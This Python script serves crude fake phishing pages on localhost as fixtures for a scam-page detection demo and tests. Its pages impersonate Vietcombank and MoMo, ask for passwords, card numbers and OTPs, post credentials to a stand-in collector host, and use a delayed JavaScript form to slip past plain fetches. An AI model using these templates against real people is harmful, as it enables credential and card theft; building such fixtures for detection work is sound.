"""Fake scam pages on localhost, for the page-inspection demo and tests. Never deploy this.

    python scripts/demo_pages.py            # serves http://127.0.0.1:8099
    SANDBOX_ALLOW_PRIVATE=1 uvicorn app:app --port 8081   (in sandbox/; local demo only)

The sandbox refuses 127.0.0.1 unless SANDBOX_ALLOW_PRIVATE=1, which is exactly right in production.

Pages (crude on purpose: they only need the signals a real kit has, not its look):
  /bank-login   static HTML: names a bank, asks for password + OTP
  /js-gift      empty HTML; JavaScript draws a "gift" form asking for card number + OTP after 300 ms.
                A plain fetch sees nothing here; only the rendered mode catches it.
  /go           302 redirect to /js-gift (redirect chain)
  /iframe       harmless shell that embeds /bank-login in an iframe
  /apk          "Spotify Premium MOD APK" download page (shape of a real one seen via OpenPhish, 2026-12)
  /momo-step1   step one of a multi-step kit: titled MoMo, asks only for a phone number (OTP comes on step two)
  /shop         ordinary page: a search box and a newsletter email field (must NOT be flagged)
"""
from __future__ import annotations

import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PAGES = {
    "/bank-login": """<!doctype html><html lang="vi"><head><meta charset="utf-8">
<title>Vietcombank - Xác thực tài khoản</title></head><body>
<h1>Vietcombank</h1><p>Tài khoản của bạn sẽ bị khoá trong vòng 24 giờ nếu không xác thực.</p>
<form action="https://collector.example/save.php" method="post">
  <label for="u">Tên đăng nhập</label><input id="u" name="username">
  <label for="p">Mật khẩu</label><input id="p" type="password" name="pw">
  <label for="o">Mã OTP</label><input id="o" name="code" autocomplete="one-time-code">
  <button>Xác nhận</button>
</form></body></html>""",
    "/js-gift": """<!doctype html><html lang="vi"><head><meta charset="utf-8"><title>Đang tải...</title></head>
<body><div id="app"></div><script>
setTimeout(() => {
  document.title = "MoMo - Quà tặng tri ân khách hàng";
  document.getElementById("app").innerHTML = `
    <h2>Chúc mừng! Bạn nhận được quà tặng 2.000.000đ từ MoMo</h2>
    <div>Nhập số thẻ để nhận tiền</div><input id="a1">
    <div>Ngày hết hạn</div><input id="a2">
    <div>Nhập mã OTP vừa gửi về điện thoại</div><input id="a3">
    <button>Nhận quà</button>`;
  try { navigator.clipboard.writeText("x"); } catch (e) {}
  document.addEventListener("contextmenu", e => e.preventDefault());
}, 300);
</script></body></html>""",
    "/iframe": """<!doctype html><html><head><meta charset="utf-8"><title>Thông báo</title></head>
<body><p>Vui lòng hoàn tất bên dưới.</p><iframe src="/bank-login" width="380" height="600"></iframe></body></html>""",
    "/apk": """<!doctype html><html lang="en"><head><meta charset="utf-8">
<title>Spotify Premium MOD APK Latest Version Download for Android 2026 - Spotify</title></head><body>
<h1>Spotify Premium</h1><h2>Features of Spotify Premium Mod APK</h2><p>Ad-Free Listening. Offline Downloads.</p>
<a href="/files/spotify-premium-mod.apk">Download APK (82 MB)</a>
<form action="/subscribe"><input type="email" name="email" placeholder="Email"></form>
</body></html>""",
    "/momo-step1": """<!doctype html><html lang="vi"><head><meta charset="utf-8"><title>MoMo - Nhận quà tri ân</title></head>
<body><h2>Chúc mừng bạn nhận được quà tặng!</h2><p>Nhập số điện thoại đăng ký ví để nhận thưởng.</p>
<form action="/step2"><input type="tel" name="phone" placeholder="Số điện thoại"><button>Tiếp tục</button></form>
</body></html>""",
    "/shop": """<!doctype html><html lang="vi"><head><meta charset="utf-8"><title>Cửa hàng hoa Mai</title></head>
<body><h1>Hoa tươi giao trong ngày</h1><form action="/search"><input name="q" placeholder="Tìm hoa..."></form>
<p>Đăng ký nhận tin khuyến mãi:</p><form action="/sub"><input type="email" name="email" placeholder="Email"></form>
</body></html>""",
}


class H(BaseHTTPRequestHandler):
    def do_GET(self):  # noqa: N802
        if self.path == "/go":
            self.send_response(302)
            self.send_header("Location", "/js-gift")
            self.end_headers()
            return
        body = PAGES.get(self.path)
        if body is None:
            self.send_response(404)
            self.end_headers()
            return
        data = body.encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def log_message(self, *a):
        pass


def serve(port: int = 8099) -> ThreadingHTTPServer:
    """Start in a background thread. port=0 picks a free port (srv.server_address[1])."""
    srv = ThreadingHTTPServer(("127.0.0.1", port), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8099
    print(f"demo scam pages on http://127.0.0.1:{port}  ({', '.join(PAGES)}, /go)")
    ThreadingHTTPServer(("127.0.0.1", port), H).serve_forever()
